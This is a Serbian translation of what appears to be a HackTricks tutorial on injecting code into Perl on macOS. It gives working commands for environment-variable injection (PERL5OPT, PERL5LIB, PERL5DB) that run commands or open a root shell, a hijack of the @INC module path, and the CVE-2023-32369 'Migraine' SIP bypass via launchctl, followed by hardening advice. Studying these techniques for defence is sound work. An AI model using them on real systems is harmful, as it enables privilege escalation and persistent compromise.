# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Убризгавање у macOS Perl апликације

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Помоћу променљиве окружења `PERL5OPT` и `PERL5LIB`

Помоћу променљиве окружења **`PERL5OPT`** могуће је натерати **Perl** да изврши произвољне команде при покретању интерпретатора (чак и **пре** него што се рашчлани прва линија циљне скрипте).  
На пример, направите ову скрипту:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Сада **извезите променљиву окружења** и покрените **perl** скрипту:

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Друга могућност је да направите Perl модул (нпр. `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Затим употребите променљиве окружења да би модул био пронађен и учитан аутоматски:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Друге занимљиве променљиве окружења

- **`PERL5DB`** – када се интерпретатор покрене са заставицом **`-d`** (програм за отклањање грешака), садржај променљиве `PERL5DB` извршава се као Perl код *унутар* контекста програма за отклањање грешака.  
  Ако можете да утичете и на окружење **и** на заставице командне линије привилегованог Perl процеса, можете да урадите нешто попут овога:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – у оперативном систему Windows ова променљива одређује коју извршну љуску ће Perl користити када треба да покрене љуску. Овде се помиње само ради потпуности, јер није релевантна за macOS.

Иако `PERL5DB` захтева прекидач `-d`, често се могу наћи скрипте за одржавање или инсталацију које се извршавају као *root* са укљученом овом заставицом ради детаљног отклањања проблема, па ова променљива представља важећи вектор за ескалацију привилегија.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Помоћу зависности (злоупотреба путање @INC)

Могуће је приказати путање укључивања које ће Perl претраживати (**`@INC`**) помоћу наредбе:

```bash
perl -e 'print join("\n", @INC)'
```

Типичан излаз у macOS-у 13/14 изгледа овако:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Неки од приказаних директоријума чак и не постоје, али **`/Library/Perl/5.30`** постоји, *није* заштићен SIP-ом и налази се *испред* директоријума заштићених SIP-ом. Зато, ако можете да пишете као *root* , можете да поставите злонамерни модул (нпр. `File/Basename.pm`) који ће *имати предност* при учитавању у било којој привилегованој скрипти која увози тај модул.

> [!WARNING]
> И даље вам је потребан **root** да бисте писали унутар `/Library/Perl`, а macOS ће приказати **TCC** упит у ком се од процеса који обавља упис тражи *пун приступ диску* .

На пример, ако скрипта увози **`use File::Basename;`** , било би могуће направити датотеку `/Library/Perl/5.30/File/Basename.pm` која садржи код под контролом нападача.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Заобилажење SIP-а помоћу Помоћника за миграцију (CVE-2023-32369 „Migraine“)

У мају 2023. Microsoft је објавио информације о **CVE-2023-32369**, надимка **Migraine**, техници након експлоатације која нападачу са привилегијама *root* омогућава да у потпуности **заобиђе заштиту интегритета система (SIP)**.  
Рањива компонента је **`systemmigrationd`**, демон са овлашћењем **`com.apple.rootless.install.heritable`**. Сваки подређени процес који овај демон покрене наслеђује то овлашћење и зато ради **ван** ограничења SIP-а.<sup>[[1]](#references)</sup>

Међу подређеним процесима које су истраживачи идентификовали налази се и интерпретатор са Apple-овим потписом:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Пошто Perl поштује `PERL5OPT` (а Bash поштује `BASH_ENV`), довољно је затровати *окружење* демона да би се омогућило произвољно извршавање кода у контексту без SIP-а:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Када се покрене `migrateLocalKDC`, `/usr/bin/perl` се покреће са злонамерном променљивом `PERL5OPT` и извршава `/private/tmp/migraine.sh` *пре него што се SIP поново омогући*. Из те скрипте, на пример, можете да копирате корисни терет у **`/System/Library/LaunchDaemons`** или доделите проширени атрибут `com.apple.rootless` како би датотека постала **неизбрисива**.

Apple је отклонио проблем у системима macOS **Ventura 13.4**, **Monterey 12.6.6** и **Big Sur 11.7.7**, али старији или незакрпљени системи и даље су подложни нападу.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Препоруке за ојачавање безбедности

1. **Уклоните опасне променљиве** – привилеговани launchd демони или cron задаци требало би да се покрећу у чистом окружењу (`launchctl unsetenv PERL5OPT`, `env -i` итд.).
2. **Избегавајте покретање интерпретатора као root** , осим ако је то заиста неопходно. Користите компајлиране бинарне датотеке или рано укините привилегије.
3. **Укључите `-T` (режим провере порекла података) у скрипте добављача** да би Perl игнорисао `PERL5OPT` и друге небезбедне опције када је провера порекла података омогућена.
4. **Редовно ажурирајте macOS** – „Migraine“ је у потпуности закрпљен у актуелним издањима.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Microsoft Security Blog – Нова рањивост у macOS-у, Migraine, могла би да заобиђе System Integrity Protection (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: 1. део – заобилажење SIP-а](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
